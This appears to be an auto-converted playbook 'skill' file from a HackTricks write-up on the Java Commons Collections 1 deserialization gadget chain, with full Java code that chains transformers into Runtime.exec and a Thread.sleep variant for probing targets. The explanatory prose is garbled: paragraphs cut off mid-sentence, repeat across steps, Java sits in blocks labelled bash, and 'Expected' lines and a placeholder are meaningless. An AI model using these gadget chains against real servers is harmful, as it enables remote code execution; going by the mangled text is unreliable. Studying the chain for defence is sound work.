---
id: challenge-commonscollection1-payload-java-transformers-to-rutime-exec-and-thread-sleep-fbecb5
name: CommonsCollection1 Payload - Java Transformers to Rutime exec() and Thread Sleep
description: At the end, due to how is lazyMap managing the chained transformers inside the get method, it's like if we were executing the following code: _Note how value is the input of each transform and the output of the previous transform , allowing the execution of a one-liner:_ Note that here it was explained the gadgets used for the ComonsCollections1 payload. But it's left how all this starts it's executing. You can see here that ysoserial, in order to execute this payload, uses an AnnotationInvocationHandler object because when this object gets deserialized, it will invoke the payload.get() functi
category: web
triggers: [commonscollection1 payload - java transformers to rutime exe, deserialization, unknown, commonscollection1, payload, java, transformers, rutime, exec, thread]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-198883d1a484
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# CommonsCollection1 Payload - Java Transformers to Rutime exec() and Thread Sleep

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-198883d1a484.json` (`TECH-20B66A7674BC6FA3`)
**Source validation:** `imported`

## When to use

- CommonsCollection1 Payload - Java Transformers to Rutime exec() and Thread Sleep
- deserialization
- Unknown

## Steps

### 1. Java Transformers to Rutime exec()

In several places you can find a java deserialization payload that uses transformers from Apache common collections like the following one: If you don't know anything about java deserialization payloads could be difficult to figure out why this code will execute a calc. First of all you need to know that a Transformer in Java is something that receives a class and transforms it to a different one.\ Also it's interesting to know that the payload being executed here is equivalent to: Or more exact

```bash
import org.apache.commons.*;
import org.apache.commons.collections.*;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.*;
import java.io.*;
import java.lang.reflect.InvocationTargetException;
import java.util.Map;
import java.util.HashMap;

public class CommonsCollections1PayloadOnly {
    public static void main(String... args) {
        String[] command = {"calc.exe"};
        final Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class), //(1)
                new InvokerTransformer("getMethod",
                        new Class[]{ String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}
                ), //(2)
                new InvokerTransformer("invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}
                ), //(3)
                new InvokerTransformer("exec",
                        new Class[]{String.class},
                        command
                ) //(4)
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map map = new HashMap<>();
        Map lazyMap = LazyMap.decorate(map, chainedTransformer);
        
        //Execute gadgets
        lazyMap.get("anything");
    }
}
```

### 2. Java Transformers to Rutime exec() (command 2)

In several places you can find a java deserialization payload that uses transformers from Apache common collections like the following one: If you don't know anything about java deserialization payloads could be difficult to figure out why this code will execute a calc. First of all you need to know that a Transformer in Java is something that receives a class and transforms it to a different one.\ Also it's interesting to know that the payload being executed here is equivalent to: Or more exact

```bash
Runtime.getRuntime().exec(new String[]{"calc.exe"});
```

### 3. Java Transformers to Rutime exec() (command 3)

In several places you can find a java deserialization payload that uses transformers from Apache common collections like the following one: If you don't know anything about java deserialization payloads could be difficult to figure out why this code will execute a calc. First of all you need to know that a Transformer in Java is something that receives a class and transforms it to a different one.\ Also it's interesting to know that the payload being executed here is equivalent to: Or more exact

```bash
((Runtime) (Runtime.class.getMethod("getRuntime").invoke(null))).exec(new String[]{"calc.exe"});
```

### 4. How

So, how is the first payload presented equivalent to those "simple" one-liners? First of all, you can notice in the payload that a chain (array) of transforms are created: If you read the code you will notice that if you somehow chains the transformation of the array you could be able to execute arbitrary commands. So, how are those transforms chained? In the last section of the payload you can see that a Map object is created. Then, the function decorate is executed from LazyMap with the map ob

```bash
String[] command = {"calc.exe"};
final Transformer[] transformers = new Transformer[]{
        //(1) - Get gadget Class (from Runtime class)
        new ConstantTransformer(Runtime.class),
                
        //(2) - Call from gadget Class (from Runtime class) the function "getMetod" to obtain "getRuntime"
        new InvokerTransformer("getMethod",
                new Class[]{ String.class, Class[].class},
                new Object[]{"getRuntime", new Class[0]}
        ), 
        
        //(3) - Call from (Runtime) Class.getMethod("getRuntime") to obtain a Runtime oject 
        new InvokerTransformer("invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, new Object[0]}
        ), 
        
        //(4) - Use the Runtime object to call exec with arbitrary commands
        new InvokerTransformer("exec",
                new Class[]{String.class},
                command
        )
};
ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
```

**Expected:** output from the last transformer executed.

### 5. How (command 2)

So, how is the first payload presented equivalent to those "simple" one-liners? First of all, you can notice in the payload that a chain (array) of transforms are created: If you read the code you will notice that if you somehow chains the transformation of the array you could be able to execute arbitrary commands. So, how are those transforms chained? In the last section of the payload you can see that a Map object is created. Then, the function decorate is executed from LazyMap with the map ob

```bash
Map map = new HashMap<>();
Map lazyMap = LazyMap.decorate(map, chainedTransformer);
lazyMap.get("anything");
```

**Expected:** output from the last transformer executed.

### 6. How (command 3)

So, how is the first payload presented equivalent to those "simple" one-liners? First of all, you can notice in the payload that a chain (array) of transforms are created: If you read the code you will notice that if you somehow chains the transformation of the array you could be able to execute arbitrary commands. So, how are those transforms chained? In the last section of the payload you can see that a Map object is created. Then, the function decorate is executed from LazyMap with the map ob

```bash
protected LazyMap(Map map, Transformer factory) {
    super(map);
    if (factory == null) {
        throw new IllegalArgumentException("Factory must not be null");
    }
    this.factory = factory;
}
```

**Expected:** output from the last transformer executed.

### 7. Java Thread Sleep

This payload could be handy to identify if the web is vulnerable as it will execute a sleep if it is.

```bash
import org.apache.commons.*;
import org.apache.commons.collections.*;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.*;
import java.io.*;
import java.lang.reflect.InvocationTargetException;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.Map;
import java.util.HashMap;

public class CommonsCollections1Sleep {
    public static void main(String... args) {
        final Transformer[] transformers = new Transformer[]{
        		new ConstantTransformer(Thread.class),
        		new InvokerTransformer("getMethod",
        		        new Class[]{
        		                String.class, Class[].class
        		        },
        		        new Object[]{
        		                "sleep", new Class[]{Long.TYPE}
        		        }),
        		new InvokerTransformer("invoke",
        		        new Class[]{
        		                Object.class, Object[].class
        		        }, new Object[]
        		        {
        		                null, new Object[] {7000L}
        		        }),
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map map = new HashMap<>();
        Map lazyMap = LazyMap.decorate(map, chainedTransformer);
        
        //Execute gadgets
        lazyMap.get("anything");
        
    }
}
```

## Placeholders to review

`TYPE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
